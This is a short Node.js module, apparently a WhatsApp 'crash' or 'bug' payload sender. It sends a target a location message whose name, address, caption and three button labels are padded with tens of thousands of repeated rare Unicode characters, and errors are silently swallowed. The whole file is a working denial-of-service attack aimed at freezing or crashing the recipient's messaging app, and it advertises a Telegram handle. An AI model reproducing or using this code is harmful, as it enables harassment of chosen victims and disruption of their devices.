'use strict';

async function Uitoya(foxspam, target) {
  try {
    const Toyaexe2 = [
      {
        buttonId: ".id1",
        buttonText: {
          displayText: "𑜦𑜠".repeat(20000)
        },
        type: 1
      },
      {
        buttonId: ".id2",
        buttonText: {
          displayText: "𑜦𑜠".repeat(20000)
        },
        type: 1
      },
      {
        buttonId: ".id3",
        buttonText: {
          displayText: "𑜦𑜠".repeat(20000)
        },
        type: 1
      }
    ];

    const Toyaexe = {
      location: {
        degreesLatitude: -1,
        degreesLongitude: -1,
        name: "FOX here 👁⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝⃝‌" + "ꦾ".repeat(15000) + "ꦽ".repeat(15000),
        address:" Telegram@AGGS9" + "ꦾ".repeat(15000) + "ꦽ".repeat(15000)
      },
      caption: "Telegram@AGGS9" + "ꦾ".repeat(15000) + "ꦽ".repeat(15000),
      footer: " ",
      Toyaexe2,
      headerType: 6
    };

    await foxspam.sendMessage(target, Toyaexe);
  } catch (err) {
  }
}

module.exports = { Uitoya: Uitoya };
